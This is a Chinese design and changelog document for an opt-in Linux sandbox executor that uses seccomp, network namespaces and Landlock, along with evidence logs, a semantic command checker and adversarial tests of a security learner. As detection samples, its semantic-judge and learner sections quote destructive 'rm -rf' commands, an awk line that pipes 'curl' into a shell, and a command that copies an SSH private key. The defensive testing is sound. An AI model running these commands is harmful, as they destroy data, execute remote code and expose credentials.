# ECS 强隔离执行器（Strongbox）

> opt-in 模块 `tuan_cli/ecs/strongbox.py`，纯标准库，不参与默认裁决路径。
> 复现：`python -m tuan_cli.ecs.box_selftest`；`python -m tuan_cli.ecs.selftest` 末尾也会连带跑一遍。

## 要解决的问题

前几轮的 `ecs/enforce.py` 做的是**平台探测**：读 Landlock ABI、NoNewPrivs/Seccomp 状态、
创建空 ruleset fd 后立即关闭，doctor 明确写 `enforced=false`、"仍需 OS 沙箱或微虚机叠加"。
`enforce.SandboxAdapter` 也只做接线体检，注释里写着"实际隔离执行由既有裁决路径发起"——
也就是说 ECS 的 `ISOLATE` 裁决到这一层并没有真跑起来。

本模块把这一步补成**真在子进程里强制**，并且把证明面剩下两源从接口占位变成真采集。

## 六条真护栏

执行前先起一个一次性探针子进程（`_probe_child`），逐项真试并记录 errno，
**不靠 `sys.platform` 猜"应该有"**：

| 护栏 | 落地动作 | 探针反证 |
|---|---|---|
| `cow_workspace` | 工作区 copytree 到临时目录，命令只在副本里跑 | 源工作区执行前后哈希快照不变 |
| `setsid` | 子进程 `os.setsid()` | 回执写入 applied |
| `no_new_privs` | `prctl(PR_SET_NO_NEW_PRIVS,1,0,0,0)` | prctl 返回 0 |
| `rlimits` | `RLIMIT_CPU/FSIZE/AS` | 探针同组值可设 |
| `netns_deny` | `unshare(CLONE_NEWNET)` | 新命名空间里连回环必须失败 |
| `seccomp_deny` | seccomp BPF 过滤 `socket/connect/sendto/sendmsg` | 加载后 `socket()` 必须被内核拒绝（EPERM） |
| `landlock_restrict_self` | ABI ≥ 1 时建 ruleset、加 `path_beneath`、真 `restrict_self` | 探针读 ABI，不支持就如实 unavailable |

出网拒绝有**两条内核级路径**：优先 netns，容器里 `unshare` 常因 `EPERM` 不可用，
此时回落到 seccomp BPF（只需 NoNewPrivs，不需要管理员权限）。两条都是真内核强制，
不是环境变量清理或命令文本过滤。BPF 程序命中被拒 syscall 时返回
`SECCOMP_RET_ERRNO(EPERM)` 而非 KILL，让拒绝可观测；架构 syscall 号按
`platform.machine()` 显式给出，未知架构返回不可用，不猜号。

一个实测教训已写进代码注释：早期版本把 `jf` 留 0 且数组多一个未初始化项，
导致所有 syscall 最终落到 `RET_ERRNO`，子进程立刻崩溃；另一个是共享 UID 容器里
`RLIMIT_NPROC` 会误杀所有合法 fork（`/bin/sh: Cannot fork`），已移除，
fork bomb 由 CPU 时间与 wall timeout 双重兜底。

## fail-closed 规则

`_required()` 给出核心护栏：`cow_workspace / setsid / no_new_privs / rlimits`，
`network="deny"` 时再加 `net_deny`（由 `netns_deny` 或 `seccomp_deny` 任一满足）。

- 探针判定两条出网路径都不可用 → **命令根本不启动**，写拒绝日志后返回；
- 子进程回执里核心护栏缺失 → `enforced=false`，结果不作为已强制，并写拒绝日志；
- 裁决非 `ISOLATE` 时，`SandboxAdapter.execute_isolated` 与 `ECS.execute_isolated` 直接拒绝执行；
- 所有异常都记原因，不静默降级裸跑。

"执行了但不宣称强制"的边界也如实说明：若探针通过、执行期回落失败，命令仍在
工作区副本 + NNP + rlimits 下运行，但 `enforced=false`、日志留痕，调用方不得据此判绿。

## 证据面三源

1. 文件树 SHA-256 差分（`enforce.collect_evidence` / `diff_snapshots`）：
   执行前后快照 → `added/removed/changed` → `write:* / delete:*` 效应集合，
   排除执行器自己写的护栏回执文件；
2. `sandbox_deny.jsonl`：拒绝、护栏缺失、已强制执行三类事件；
3. `proxy_access.jsonl`：出网策略判定与所用内核护栏，标注 `source=kernel-policy`，
   **明确不是代理抓包**。

两源都是 append-only JSONL 哈希链：每条带 `prev`，`hash = sha256(规范 JSON)`，
`EvidenceLog.verify_chain()` 可验链完整与篡改。执行结果里的 `observed` 会喂给
`ProofPlane.verify` 做「实际效应 ⊆ 声明效应」校验；清单 `opaque` 时证明面判不符并告警，
不把不透明清单包装成通过。

## 接线

- `enforce.SandboxAdapter.execute_isolated()`：ECS `ISOLATE` → 真起强隔离子进程；
- `ECS.execute_isolated(verdict, command, workspace)`：仅 `ISOLATE` 可走，
  把证书与效应清单随行，`proof.mismatch` 与 `strongbox.not_enforced` 写入 `alerts`；
- `enforce.doctor()`：报告 `strongbox` 档位（`strongbox-enforced` / `derived-only`）、
  逐护栏 ok/detail、两源证据条数与链完整度；策略版本升到 `ecs-enforce-p2`；
- 工作台安全面板在 `/api/ecs/doctor` 返回 `strongbox` 与 `evidence` 时，
  追加一行显示档位、已生效护栏与证据链条数；字段缺失就不加这一行（见
  `docs/preview/README.md` 的 `*` 预览扩展端点约定）。

## 边界

- 只在 fork 出的子进程里改权限，主进程权限不变；探测与空 ruleset 都不 `restrict_self`。
- 本验证环境 Landlock `ENOSYS`、`unshare` `EPERM`，实际生效的是
  `no_new_privs + rlimits + seccomp_deny`；netns 与 Landlock 路径有代码与探针，
  但未在该内核实测，doctor 如实标 unavailable。
- 微虚机后端、`landlock_restrict_self` 在有 ABI 的机器上、三平台完整基准仍属后续；
  默认出网姿态、`config.schema.json`、`core/ledger.py` 均未改，不混进"已修"。
- 面对带内核漏洞的恶意原生代码，ECS 仍是控制平面，需要微虚机执行面叠加。

## 生产裁决路径接线（opt-in）

此前 `SandboxManager._execute_backend` 的 `local` 分支注释明确写着
"裸跑(非 OS 级隔离), 交由上层 enforce 决定是否接受"；而本容器
`pick_backend("auto")` 返回的就是 `local`。实测发现禁网裁决会被
`plan_egress` 前置拒绝（`egress fail-closed: 当前后端 local 没有 OS 级出网隔离
能力`），**允许网络的 ISOLATE 裁决则真的落到裸跑**。

新增策略开关 `sandbox.strongbox_on_local`（`DEFAULT_POLICY` 里默认 `False`）：

- 关闭时：既有裁决路径逐字节不变，egress 前置拒绝照旧；
- 开启时：`_execute_backend` 把 `backend` 视为 `strongbox`，
  `egress_plan.STRONG_BACKENDS` 已登记它（有 OS 级出网隔离、无域名级过滤），
  于是禁网裁决不再被"local 无能力"提前拒掉，而由 strongbox 的
  netns/seccomp 内核护栏真落地；执行分支改走 `_execute_strongbox`。
- `_execute_strongbox` 把 `SandboxExecResult.enforced` 严格等于 strongbox 的
  真护栏回执；`not executed` 或 `not enforced` → `terminal_refusal=True`
  且 `returncode=-1`，并写一条 `sandbox_deny` 证据。**不会退化成裸跑**。

同时 `core/sandbox_provider.py` 注册 `StrongboxSandbox` 后端：
`SandboxProvider.create("strongbox")` 可用，`healthcheck()` 只在
`strongbox.doctor()["tier"] == "strongbox-enforced"` 时返回 available，
`run()` 同样 fail-closed，`available_backends()` 会把它列进去。

实测：开启后禁网裁决 `backend=strongbox / enforced=True / decided=True`，
源工作区零改动、差分拿到 `write:box.txt`；允许网络档也走 strongbox 但
不要求 `net_deny`；伪造探针双缺时 `terminal_refusal=True`、`pwn.txt`
从未创建。`tests/test_sandbox*.py` 与 `test_fail_closed_regressions.py`
共 **123 passed**（`--noconftest`），默认行为未回归。

## 三平台基准装置

`tuan_cli/ecs/box_bench.py` 交付**存档格式、真跑装置与判红门禁**，不是三平台结论：

- 固定 4 任务 × 3 次真调 `strongbox.execute`，记 enforced / guards /
  observed / returncode / elapsed 与耗时方差；
- `run_platform()` 只允许本机平台，指定别的平台直接返回
  `unavailable`（"不能在本机为 darwin 生成存档"）；
- 存档带 `platform`，`assemble()` 把未跑平台显式列 `not_run`；
- `gate()` 判红：单平台自评 / 无 platform / 无方差 / 无逐次记录 /
  伪造其它平台数字，一律 `GATE-BOX-*` refused；
- `doctor()` 给 release_gate 与工作台用的状态摘要（`wiring` 段说明开关与
  默认关闭），**不真跑 12 次子进程**；`completion/release_gate.py` 的
  `three_platform()` 只把装置状态并入 facts，仍报 `device-ready`、
  `resolved 0/3`，不因装置存在就宣称三平台完成。

本机（linux）跑了 12/12 次 enforced，另两平台仍 `not_run`；
宣称三平台完成被 `GATE-BOX-000/002` 拒绝，伪造 0 方差空存档被
`GATE-BOX-004/005` 抓到。

## 回归

`python -m tuan_cli.ecs.box_selftest` 扩到**八组 71/71**：
新增 `wiring2`（16 项，生产接线、开关默认关闭、provider 工厂、
护栏双缺终态拒绝）与 `bench`（10 项，基准装置与门禁），
并接入 `ecs.selftest` 尾部。

## 第三条判据与学习层对抗评估

回应评审「要真正上新档次还差五件事」里可在本机落地的两件：
**语义/结构化判定**（第 1 件）与**学习层对抗评估**（第 5 件）。
两者都是 opt-in、纯标准库、不改 `effects/parse.py` / `core/security_learner.py` 一行。

### 语义/结构化判据 `ecs/semantic_judge.py`

不重写 shell 解析器，也不假装能做完整 AST。它把命令按控制符切段、
`shlex` 词法化，与 `effects.analyze` 的 EffectSet **并立交叉核对**，
用 7 条显式规则找「效应清单已经给出结论、但目标或内层语义尚未判定」的形状：

| 规则 | 含义 |
|---|---|
| S1 | 清单目标含未展开占位符（`{}`、`$var`、通配符） |
| S2 | `-exec` / `-ok` / `xargs` 内层命令未展开 |
| S3 | awk/perl/ruby/node/php/sed 内联执行且效应层未标 opaque |
| S4 | `bash -c` / `eval` / 命令替换等 shell 元语言内层 |
| S5 | heredoc / 进程替换，内容不可静态判定 |
| S6 | 写目标含变量或设备/系统路径 |
| S7 | 清单为空但存在内联执行（漏报嫌疑） |

结论只有三种：`agree`（不干扰既有裁决）、`declared_opaque`（效应层已声明，
交隔离）、`undeclared_semantics`（**要求 ISOLATE/人工**）。
现场实测抓到 3 个未声明缺口：
`xargs -I{} rm -rf {} < list`（S1/S2，清单给 `delete:{}`）、
`find / -name x -exec sh -c "rm -rf {}" \;`（S2）、
`awk 'BEGIN{system("curl x | sh")}'`（S3）；
`perl -e 'system("rm -rf /")'` 与效应层 `opaque` 一致，`echo hi` /
`cat README.md` 正常放行。`ECS.cross_check_semantics()` 是 opt-in 入口，
`submit()` 既有裁决路径不变。

### 学习层对抗评估装置 `ecs/learner_adversarial.py`

真调 `SecurityLearner(persist=False)`，四套件 + 判红门禁：

- **投毒** A1：60 次不可信来源 `safe` 全部被 `untrusted_source` /
  `hard_redline_immutable` 拒绝；红线分数 70.0 → 70.0，
  评审点名的 `cp ~/.ssh/id_rsa` 形状用可信来源投毒 20 次仍 70.0 → 70.0
- **漂移** A2：120 次同向反馈后 `verify()` 无 issue、权重在
  [-60, 200]、9 个高危地板键守住（实际仅 1 次权重写回，如实记录）
- **回放** A3：良性样本 60 次重放不放大（0.0 → 0.0），
  danger 达目标后 `already_correct`，不无限推高
- **冷启动** A4：新 learner 的 41 个静态规则权重逐键等价、
  `updates=0`、119 个特征键无发散

`gate()` 对缺套件、失败、无 facts、非真学习器证据、以及「证据不足却
宣称通过」判红（ADV-000~004）。**诚实边界**：装置证明的是
「学习层不会被带偏」，不是外部红队结论；公开绕过挑战仍需征集。

**一个接线教训**：最初让 `enforce.doctor()` 直接调 `learner_adversarial.doctor()`
真跑全套，实测一次 26.7s，把 `/api/ecs/doctor` 拖到 49s 才响应 ——
违背了上一轮给 `box_bench.doctor()` 定的「doctor 不真跑」原则。
现改为进程级缓存 + 默认轻量（0.0s，只报装置状态），数字由显式
`run_all()` 产出；工作台改从 `/api/ecs/bench` 拿真值 4/4，
doctor 字段只用于显示装置就绪。

### 回归与面板

`box_selftest` 扩到**十组 94/94**（`semantic` 11 项、`adversarial` 12 项），
`ecs.selftest` 尾部连带通过。`enforce.doctor()` 新增 `semantic_judge`
与 `adversarial` 字段；工作台安全面板加「语义判据 7 规则 · 未声明缺口
3 项」，并新增独立 `#ecsAdvLine` 显示「学习层对抗 4 / 4 ·
real-learner-adversarial」。前端实测暴露并修掉一个真缺陷：`esc()` 只接受
字符串，套件数/得分是数字时抛异常被 Promise 静默吞掉，导致状态行空白。

**边界**：语义判据是第三条并立判据而非完整 AST，命中只表示
「语义未判定」不等于「一定危险」；对抗评估不是外部红队；
默认出网姿态、`config.schema.json`、契约快照、README 生成数字、
十语种 key、`server.py` 冻结面与默认前端拼装均未改。

## 闭环：三套装置串成一条真链

前三轮分别交付了语义判据、强隔离执行、ECS 证明闭环的**零件**，但各有
一句诚实的限定没消掉：语义判据只返回 `undeclared_semantics` 说"要求
ISOLATE/人工"却没进裁决；`strongbox.execute` 内部 `new ProofPlane()` 自己
验，`ECS.proof.bus` 不增长；`ECS.verify` 的"不符即终止+回滚+吊销令牌+告警"
只被单测直接调，从未接过真实执行产生的 observed。

本轮把三者接起来，全部 opt-in、默认关闭：

1. **提交期语义门**：`ECS(semantic_gate=True)` 时，`submit()` 在效应面
   编译后调 `semantic_judge.cross_check`。命中 `undeclared_semantics` →
   `Verdict.ISOLATE`（`observe_only` 时 ASK）、`needs_human=True`、
   规则号与证据写进 reasons、执行面如实降级一次。判据层自身异常也按
   fail-closed 交隔离/人工，不静默放行。关闭时 `submit()` 默认路径不变：
   `xargs -I{} rm -rf {} < list` 仍走 REWRITE，开启后变 ISOLATE。
2. **执行后证明闭环** `ECS.execute_and_verify(verdict, command, workspace)`：
   真起 strongbox 子进程 → 拿它的**真文件树 SHA-256 差分**当 observed →
   走 `self.verify()` 完整闭环（终止进程树 / 回滚 COW 层 / 吊销令牌 /
   告警 / 记 bench / recovery.undo）→ 回填 `proof_events`、`revoked`、
   `alerts`。两份证明结论并列保留（`proof` 来自 ECS 证明面，
   `strongbox_proof` 来自 strongbox 内部独立 ProofPlane），不互相覆盖、
   不挑好看的报。`execute_isolated` 的告警改名 `proof.strongbox_mismatch`，
   与 ECS 证明面的 `proof.mismatch` 区分。
3. **无证书不伪造**：ISOLATE 裁决通常 `certificate=None`（`_verdict`
   短路返回）。此时真执行仍发生，但 `loop=proof_not_verifiable`、
   `proof.ok=False`、告警 `proof.no_certificate`，绝不造一张证书来换绿灯。

**实测暴露并修掉一个真·假绿**：`execute_and_verify` 早期读
`out.get("strongbox_observed")`，而 `StrongboxResult.to_dict()` 的字段名是
`observed`（`strongbox_observed` 是 `SandboxManager._execute_strongbox`
的 `SandboxExecResult` 字段名）。结果 observed 恒为空，**声明空清单却真写
`leak.txt` 的漏报场景被 ECS.verify 判成"声明覆盖实际效应"**。修正后：
合规场景 `loop=verified / actions=['ledger-commit'] / proof_events 增长`；
漏报场景 `loop=mismatch_closed / undeclared=['write:leak.txt']`，
`actions` 含 `terminate-process-tree / rollback-cow-layer /
revoke-capability-token / alert`，`revoked` 增长，源工作区零改动。
`rollback-0-effects` 是如实事实：本次未调 `commit()`，recovery journal 为空，
COW 副本丢弃即回滚，不谎称恢复了文件内容。

`enforce.doctor()` 新增轻量 `closed_loop` 字段（不真执行），
`ECS.doctor()` 报 `semantic_gate` 开关；工作台安全面板据此追加一行
「闭环：语义门默认关闭 · 执行后证明真接 ECS.verify · ...」。

### 回归

`box_selftest` 扩到**十一组 114/114**（`closed_loop` 20 项：语义门默认关闭 /
默认路径不变 / 缺口变 ISOLATE / 无证书 fail-closed / observed 真喂入 /
漏报不假绿 / 全闭环动作 / 令牌吊销 / 源工作区不变），
`ecs.selftest` 尾部连带通过。

**边界**：语义门与 `strongbox_on_local` 一样默认关闭；闭环需显式构造带
证书的 ISOLATE 裁决才能走 `self.verify()`；`rollback-0-effects` 如实反映
recovery journal 为空；微虚机后端、三平台实机、公开红队挑战仍是后续。
